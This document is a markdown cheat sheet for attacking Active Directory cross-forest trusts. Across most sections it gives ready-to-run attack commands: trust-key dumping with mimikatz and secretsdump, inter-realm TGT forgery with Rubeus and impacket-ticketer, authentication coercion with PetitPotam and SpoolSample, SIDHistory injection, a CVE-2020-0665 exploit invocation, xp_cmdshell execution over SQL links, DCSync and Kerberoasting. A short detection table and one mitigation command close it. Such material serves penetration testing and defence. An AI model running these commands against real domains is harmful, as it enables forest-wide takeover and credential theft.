# Cross-Forest Trusts

Active Directory forest and external trusts allow authentication across domain and forest boundaries via Kerberos referrals. Compromising a trusting or trusted domain can expose resources, identities, or full administrative control across the trust boundary.

---

## Key Components & Trust Types

| Trust Type | Direction | Notes |
|---|---|---|
| **One-way (Outgoing)** | `A -> B` | Users from `A` can access resources in `B` (`B` trusts `A`) |
| **One-way (Incoming)** | `B -> A` | Users from `B` can access resources in `A` (`A` trusts `B`) |
| **Two-way (Bidirectional)** | `A <-> B` | Both sides trust each other |
| **External Trust** | Domain-level | Non-transitive, between specific domains only |
| **Forest Trust** | Forest-level | Transitive within each forest |

| Component | Role |
|---|---|
| **TDO (Trusted Domain Object)** | Stores trust metadata (SIDs, namespaces, trust key) |
| **Trust Key** | Shared secret between forests used to encrypt/sign inter-forest referral TGTs |
| **SID Filtering** | Strips privileged foreign SIDs (`RID < 1000` and non-domain SIDs) from inter-forest tickets |
| **Kerberos Referral** | Routes ticket requests across forests via the inter-realm `krbtgt/<TARGET_DOMAIN>` TGT |
| **`SIDHistory`** | Migration attribute carrying SIDs from another domain inside a user's Kerberos PAC |

---

## 1. Enumeration — Forest Trust Mapping

### 1.1 PowerView

```powershell
# List trusts, cross-forest trusts, and full trust chain map
Get-DomainTrust
Get-DomainTrust | Where-Object { $_.TrustType -eq 'Forest' }
Get-DomainTrustMapping
Get-DomainTrust -Domain '<TARGET_DOMAIN>'
Get-ForestTrust

# Enumerate DCs, users, groups, and computers in the trusted forest
Get-DomainController -Domain '<TARGET_DOMAIN>'
Get-DomainUser -Domain '<TARGET_DOMAIN>'
Get-DomainGroup -Domain '<TARGET_DOMAIN>'
Get-DomainComputer -Domain '<TARGET_DOMAIN>'
```

### 1.2 AD PowerShell Module

```powershell
Get-ADTrust -Filter *
Get-ADTrust -Filter 'IntraForest -ne $true'
Get-ADTrust -Filter * -Properties TrustAttributes | Select-Object Name, TrustDirection, TrustAttributes

# Key TrustAttributes bitmasks:
# 0x4   = QUARANTINED_DOMAIN (SID Filtering ON)
# 0x8   = FOREST_TRANSITIVE (Forest Trust)
# 0x200 = CROSS_ORGANIZATION_ENABLE_TGT_DELEGATION (TGT delegation enabled)
# 0x800 = PAM_ENABLED (Privileged Access Management trust)
```

### 1.3 BloodHound & Built-In Windows Tools

See [BloodHound & SharpHound](bloodhound.md) for collection across trusts (`--use-gc` or collecting each domain). Look for `CrossForestTrust` (`TrustedBy`), `AbuseTGTDelegation`, and `SpoofSIDHistory` edges.

```cmd
netdom query trust
nltest /domain_trusts /all_trusts
nltest /sc_verify:<TARGET_DOMAIN>
```

---

## 2. Trust Direction & Cross-Forest Reconnaissance

```powershell
# Check direction and attributes (Outgoing = we can authenticate into TargetName; Incoming = they can authenticate into SourceName)
Get-DomainTrust | Select-Object SourceName, TargetName, TrustDirection, TrustAttributes

# Enumerate groups, Domain Admins, and foreign group members in the target forest
Get-DomainGroup -Domain '<TARGET_DOMAIN>' | Select-Object Name
Get-DomainGroupMember -Identity 'Domain Admins' -Domain '<TARGET_DOMAIN>' -Recurse
Get-DomainForeignGroupMember -Domain '<TARGET_DOMAIN>'

# Enumerate users and SPN accounts in the target forest
Get-DomainUser -Domain '<TARGET_DOMAIN>' | Select-Object samaccountname, description, memberof
Get-DomainUser -SPN -Domain '<TARGET_DOMAIN>' | Select-Object SamAccountName, ServicePrincipalName
```

---

## 3. Trust Account Attack

Every trust creates a trust account (ending in `$`) with a shared inter-realm trust key. With Domain Admin in the source forest, dumping this key lets you forge inter-realm referral TGTs (`krbtgt/<TARGET_DOMAIN>`).

### 3.1 Dump Trust Keys (DA)

```cmd
mimikatz.exe "lsadump::trust /patch" exit
SafetyKatz.exe "lsadump::trust /patch"
```

```bash
# Linux alternative via DCSync on the trust account (<TARGET_NETBIOS>$)
impacket-secretsdump '<SOURCE_DOMAIN>/<USERNAME>:<PASSWORD>@<SOURCE_DC_IP>' -just-dc -just-dc-user '<TARGET_NETBIOS>$'
```

### 3.2 Forge Inter-Realm TGT

```powershell
# Get target domain SID
Get-DomainSID -Domain '<TARGET_DOMAIN>'
```

```cmd
Rubeus.exe silver /user:Administrator /ldap /service:krbtgt/<TARGET_DOMAIN> /rc4:<TRUST_RC4_KEY> /sids:<TARGET_DOMAIN_SID>-<RID> /nowrap
```

> **OPSEC Note:** SID Filtering blocks well-known privileged RIDs (`< 1000`, such as `512` Domain Admins) unless SID Filtering is disabled. Custom groups with `RID > 1000` are not stripped by default. See **Section 10 (ExtraSids)** for the full workflow.

---

## 4. Unconstrained Delegation — Cross-Forest

If a server in Forest A has Unconstrained Delegation and a DC or admin from Forest B authenticates to it (or is coerced), its TGT is cached in memory and can be extracted to DCSync Forest B. See [Unconstrained & Constrained Delegation](delegation-unconstrained-constrained.md) for full details.

```powershell
# 1. Find non-DC servers with Unconstrained Delegation
Get-DomainComputer -Unconstrained | Where-Object { $_.name -notlike '*DC*' } | Select-Object name, dnshostname
```

```cmd
:: 2. Monitor for incoming TGTs on the unconstrained delegation server
Rubeus.exe monitor /interval:5 /nowrap

:: 3. Coerce authentication from the target forest DC (e.g., SpoolSample / PetitPotam / Coercer)
SpoolSample.exe <TARGET_DC_FQDN> <UNCONSTRAINED_SERVER_FQDN>
```

```bash
# Coercion from Linux
PetitPotam.py -u '' -p '' <UNCONSTRAINED_SERVER_FQDN> <TARGET_DC_FQDN>
coercer coerce -l <UNCONSTRAINED_SERVER_FQDN> -t <TARGET_DC_FQDN> -u '<USERNAME>' -p '<PASSWORD>' -d '<SOURCE_DOMAIN>'
```

```cmd
:: 4. Import captured TGT (Rubeus or Mimikatz) and DCSync the target forest
Rubeus.exe ptt /ticket:<BASE64_KIRBI>
mimikatz.exe "sekurlsa::tickets /export" exit
mimikatz.exe "lsadump::dcsync /domain:<TARGET_DOMAIN> /user:Administrator" exit
```

```bash
# Or DCSync from Linux using the converted .ccache
KRB5CCNAME=<CCACHE_FILE> impacket-secretsdump -k -no-pass '<TARGET_DOMAIN>/<TARGET_DC>$@<TARGET_DC_FQDN>' -just-dc
```

---

## 5. `SIDHistory` Injection Attack

If SID Filtering (`0x4` / `QUARANTINED_DOMAIN`) is disabled on the trust, injecting a privileged target-forest SID (e.g., `S-1-5-21-...-512`) into a source-forest user's `SIDHistory` grants those privileges across the trust. For the full `SIDHistory` guide (local/intra-domain injection, DSInternals/ADSI, `ExtraSIDs` forgery, Silver + `ExtraSIDs`, and SID Filtering verification), see [SID History Abuse](sid-history.md).

```powershell
# 1. Verify SID Filtering is disabled (TrustAttributes does NOT include 0x4)
Get-ADTrust -Filter * -Properties TrustAttributes |
  Select-Object Name, @{n='SIDFilteringOff';e={($_.TrustAttributes -band 0x4) -eq 0}}

# 2. Get target forest Domain Admins SID
Get-DomainGroup -Identity 'Domain Admins' -Domain '<TARGET_DOMAIN>' | Select-Object ObjectSID
```

```cmd
:: 3. Inject SIDHistory on the source DC (requires DA)
mimikatz.exe "privilege::debug" "sid::patch" "sid::add /sam:<USERNAME> /new:<TARGET_DOMAIN_SID>-512" exit
```

```powershell
# Verify injection
Get-ADUser '<USERNAME>' -Properties SIDHistory | Select-Object SIDHistory
```

```bash
# 4. Authenticate to the target forest with a fresh TGT
impacket-getTGT '<SOURCE_DOMAIN>/<USERNAME>:<PASSWORD>' -dc-ip <SOURCE_DC_IP>
export KRB5CCNAME='<USERNAME>.ccache'
impacket-smbclient -k -no-pass '//<TARGET_DC_FQDN>/C$'
impacket-secretsdump -k -no-pass '<TARGET_DOMAIN>/<USERNAME>@<TARGET_DC_FQDN>'
```

---

## 6. SID Filter Bypass — CVE-2020-0665

When `CROSS_ORGANIZATION_ENABLE_TGT_DELEGATION` (`0x200`) is set on an unpatched DC trust (`KB4490435` missing), an attacker in the trusting forest can request TGT delegation across the trust.

```powershell
# Check for TGT delegation flag (0x200)
Get-ADTrust -Filter * -Properties TrustAttributes |
  Select-Object Name, @{n='TGTDelegation';e={($_.TrustAttributes -band 0x200) -ne 0}}
```

```bash
# Exploit PoC (github.com/gunzf0x/CVE-2020-0665)
python3 cve-2020-0665.py -u '<USERNAME>' -p '<PASSWORD>' \
  -d '<SOURCE_DOMAIN>' -dc-ip <SOURCE_DC_IP> \
  -target-domain '<TARGET_DOMAIN>' -target-user Administrator
```

```cmd
:: Mitigation (disable TGT delegation on the trust)
netdom trust <SOURCE_DOMAIN> /d:<TARGET_DOMAIN> /enableTgtDelegation:No
```

---

## 7. Abusing SQL Server Links

SQL Server linked servers often span forest boundaries and run under privileged security contexts without needing AD trust key abuse. See [MSSQL (Port 1433)](../services/mssql.md) for general MSSQL exploitation.

```powershell
Import-Module .\PowerUpSQL.ps1

# Discover SQL instances and crawl linked server chains
Get-SQLInstanceDomain | Get-SQLServerInfo -Verbose
Get-SQLInstanceDomain -DomainController <TARGET_DC_FQDN> -Username '<TARGET_DOMAIN>\<USERNAME>' -Password '<PASSWORD>'
Get-SQLServerLink -Instance '<SOURCE_SQL_FQDN>' -Verbose
Get-SQLServerLinkCrawl -Instance '<SOURCE_SQL_FQDN>' -Verbose

# Execute commands across the linked server chain (prefer EXECUTE AS / link impersonation over xp_cmdshell where possible for lower noise)
Get-SQLServerLinkCrawl -Instance '<SOURCE_SQL_FQDN>' -Query "exec master..xp_cmdshell 'whoami'"
Get-SQLServerLinkCrawl -Instance '<SOURCE_SQL_FQDN>' -Query "EXECUTE('sp_configure ''xp_cmdshell'',1;reconfigure') AT [<TARGET_SQL_FQDN>]"
Get-SQLServerLinkCrawl -Instance '<SOURCE_SQL_FQDN>' -Query "EXECUTE('exec master..xp_cmdshell ''whoami''') AT [<TARGET_SQL_FQDN>]"
```

---

## 8. Foreign Security Principals & Cross-Forest ACLs

Users from a trusted forest added to groups or ACLs in the trusting forest appear as Foreign Security Principals (FSPs). Compromising that foreign user grants their privileges in the target forest.

```powershell
# Enumerate FSPs and foreign group memberships
Get-ADObject -Filter {objectClass -eq 'foreignSecurityPrincipal'} | Select-Object DistinguishedName, objectSid
Get-DomainForeignGroupMember -Domain '<TARGET_DOMAIN>'
Find-ForeignUser -Verbose
Find-ForeignGroup -Verbose

# Check foreign members in privileged groups and cross-forest ACLs
Get-DomainGroupMember -Identity 'Administrators' -Domain '<TARGET_DOMAIN>' |
  Where-Object { $_.MemberDomain -ne '<TARGET_DOMAIN>' }
Find-InterestingDomainAcl -ResolveGUIDs -Domain '<TARGET_DOMAIN>' |
  Where-Object { $_.IdentityReferenceDomain -ne '<TARGET_DOMAIN>' }
```

```powershell
# Lateral movement when you control a foreign user with target access
Enter-PSSession -ComputerName '<TARGET_DC_FQDN>' -Credential (Get-Credential '<SOURCE_DOMAIN>\<USERNAME>')
```

```bash
nxc smb <TARGET_DC_FQDN> -u '<SOURCE_DOMAIN>\<USERNAME>' -p '<PASSWORD>'
impacket-secretsdump '<SOURCE_DOMAIN>/<USERNAME>:<PASSWORD>@<TARGET_DC_FQDN>'
```

---

## 9. Abusing PAM Trusts

Microsoft Privileged Access Management (PAM) uses a hardened bastion forest (`PAM_ENABLED` = `0x800`) and `msDS-ShadowPrincipal` objects to grant time-limited privileged group memberships into a production forest. If the bastion forest is compromised, those shadow memberships expose production.

```powershell
# Detect PAM trust (0x800) and shadow principal objects
Get-ADTrust -Filter * -Properties TrustAttributes |
  Select-Object Name, @{n='PAMEnabled';e={($_.TrustAttributes -band 0x800) -ne 0}}
Get-ADObject -SearchBase 'CN=Shadow Principal Configuration,CN=Services,CN=Configuration,DC=<BASTION_DOMAIN>,DC=<TLD>' -Filter * -Properties *
Get-ADObject -Filter {objectClass -eq 'msDS-ShadowPrincipal'} -Properties *

# Check bastion users mirrored into production groups
Get-DomainGroupMember -Identity 'Domain Admins' -Domain '<PROD_DOMAIN>' |
  Where-Object { $_.MemberDomain -eq '<BASTION_DOMAIN>' }

# If bastion shadow admin is compromised:
Enter-PSSession -ComputerName '<PROD_DC_FQDN>' -Credential '<BASTION_DOMAIN>\<SHADOW_ADMIN>'
```

```bash
impacket-secretsdump '<BASTION_DOMAIN>/<SHADOW_ADMIN>:<PASSWORD>@<PROD_DC_FQDN>' -just-dc
```

---

## 10. ExtraSids Attack — Inter-Forest TGT Forging

Forges an inter-realm TGT with extra target-forest SIDs (`RID > 1000` to bypass default SID Filtering, or `519` Enterprise Admins if SID Filtering is disabled).

```cmd
:: 1. Dump trust key on source DC (DA)
mimikatz.exe "lsadump::trust /patch" exit
```

```powershell
# 2. Get target forest group SID (custom group with RID > 1000, or -519 if SID filtering is off)
Get-DomainGroup -Identity '<TARGET_CUSTOM_ADMIN_GROUP>' -Domain '<TARGET_DOMAIN>' | Select-Object ObjectSID
```

```cmd
:: 3. Forge inter-realm TGT with RC4 or AES256 trust key
Rubeus.exe silver /user:Administrator /ldap /service:krbtgt/<TARGET_DOMAIN> /rc4:<TRUST_RC4_KEY> /domain:<SOURCE_DOMAIN> /sids:<TARGET_GROUP_SID> /nowrap
Rubeus.exe silver /user:Administrator /ldap /service:krbtgt/<TARGET_DOMAIN> /aes256:<TRUST_AES256_KEY> /domain:<SOURCE_DOMAIN> /sids:<TARGET_GROUP_SID> /nowrap

:: 4. Request service ticket in target forest and load into memory
Rubeus.exe asktgs /service:cifs/<TARGET_DC_FQDN> /dc:<TARGET_DC_FQDN> /ptt /ticket:<BASE64_INTER_REALM_TGT>
Rubeus.exe klist
dir \\<TARGET_DC_FQDN>\C$
```

```bash
# Linux equivalent using impacket-ticketer & secretsdump
impacket-ticketer -nthash '<TRUST_RC4_KEY>' -domain-sid '<SOURCE_DOMAIN_SID>' -domain '<SOURCE_DOMAIN>' \
  -spn 'krbtgt/<TARGET_DOMAIN>' -extra-sid '<TARGET_GROUP_SID>' Administrator
export KRB5CCNAME=Administrator.ccache
impacket-secretsdump -k -no-pass '<TARGET_DOMAIN>/Administrator@<TARGET_DC_FQDN>'
```

---

## 11. Cross-Forest Kerberoasting

Any valid user in the source forest can request TGS tickets for SPN accounts in a trusting/trusted forest without special privileges. See [Kerberoasting](kerberoasting.md) and [Kerberos Cracking](../password-cracking/kerberos.md).

```powershell
# Enumerate SPNs in target forest
Get-DomainUser -SPN -Domain '<TARGET_DOMAIN>' | Select-Object SamAccountName, ServicePrincipalName, MemberOf
Get-ADUser -Filter {ServicePrincipalName -ne $null} -Properties ServicePrincipalName -Server '<TARGET_DC_FQDN>'
```

```bash
# Impacket cross-forest Kerberoasting
impacket-GetUserSPNs '<SOURCE_DOMAIN>/<USERNAME>:<PASSWORD>' \
  -target-domain '<TARGET_DOMAIN>' -dc-ip <TARGET_DC_IP> -request -outputfile <KERBEROAST_OUTPUT>

# Crack offline
hashcat -m 13100 <KERBEROAST_OUTPUT> <WORDLIST> -r <RULE_FILE>
```

```cmd
Rubeus.exe kerberoast /domain:<TARGET_DOMAIN> /dc:<TARGET_DC_FQDN> /outfile:<KERBEROAST_OUTPUT> /nowrap
```

---

## 12. Scenario Matrix & Detection

### Scenario Matrix

| Attack | Requirement | SID Filtering Impact | Key Tools |
|---|---|---|---|
| **Cross-Forest Kerberoasting** | Domain user + trust | No impact | `impacket-GetUserSPNs`, `Rubeus.exe` |
| **Foreign Security Principals** | Compromised foreign user | No impact | PowerView, `Enter-PSSession`, `nxc` |
| **Trust Account / ExtraSids** | DA in source + trust key | Blocks `RID < 1000` (bypassed via custom `RID > 1000`) | `mimikatz`, `Rubeus.exe`, `impacket-ticketer` |
| **`SIDHistory` Injection** | DA + SID Filtering OFF | Blocked when SID Filtering is ON | `mimikatz` (`sid::add`) |
| **Unconstrained Delegation CF** | Control unconstrained server | No impact | `SpoolSample`, `PetitPotam`, `Coercer`, `Rubeus` |
| **SID Filter Bypass (`CVE-2020-0665`)** | Unpatched DC + `0x200` flag | Bypassed | `cve-2020-0665.py` |
| **SQL Server Link Abuse** | SQL link permissions | No impact | `PowerUpSQL`, `impacket-mssqlclient` |
| **PAM Trust Abuse** | DA in bastion forest | No impact | AD Module, PowerView, `impacket-secretsdump` |

### Detection — Event ID Reference

| Attack | Event ID | Where |
|---|---|---|
| Kerberoasting across trust | `4769` (TGS with RC4) | Target DC |
| `SIDHistory` injection | `4765`, `4766` | Source DC |
| ExtraSids / TGT forging | `4768`, `4769` anomalies | Target DC |
| DCSync via trust | `4662` (replication rights used) | Source/Target DC |
| Coercion (`PrinterBug` / `PetitPotam`) | `4624` (unexpected machine auth) | Unconstrained server |
| SQL `xp_cmdshell` | SQL Audit Logs | SQL Server |
| PAM Shadow Group access | `4728`, `4756` | Bastion DC |
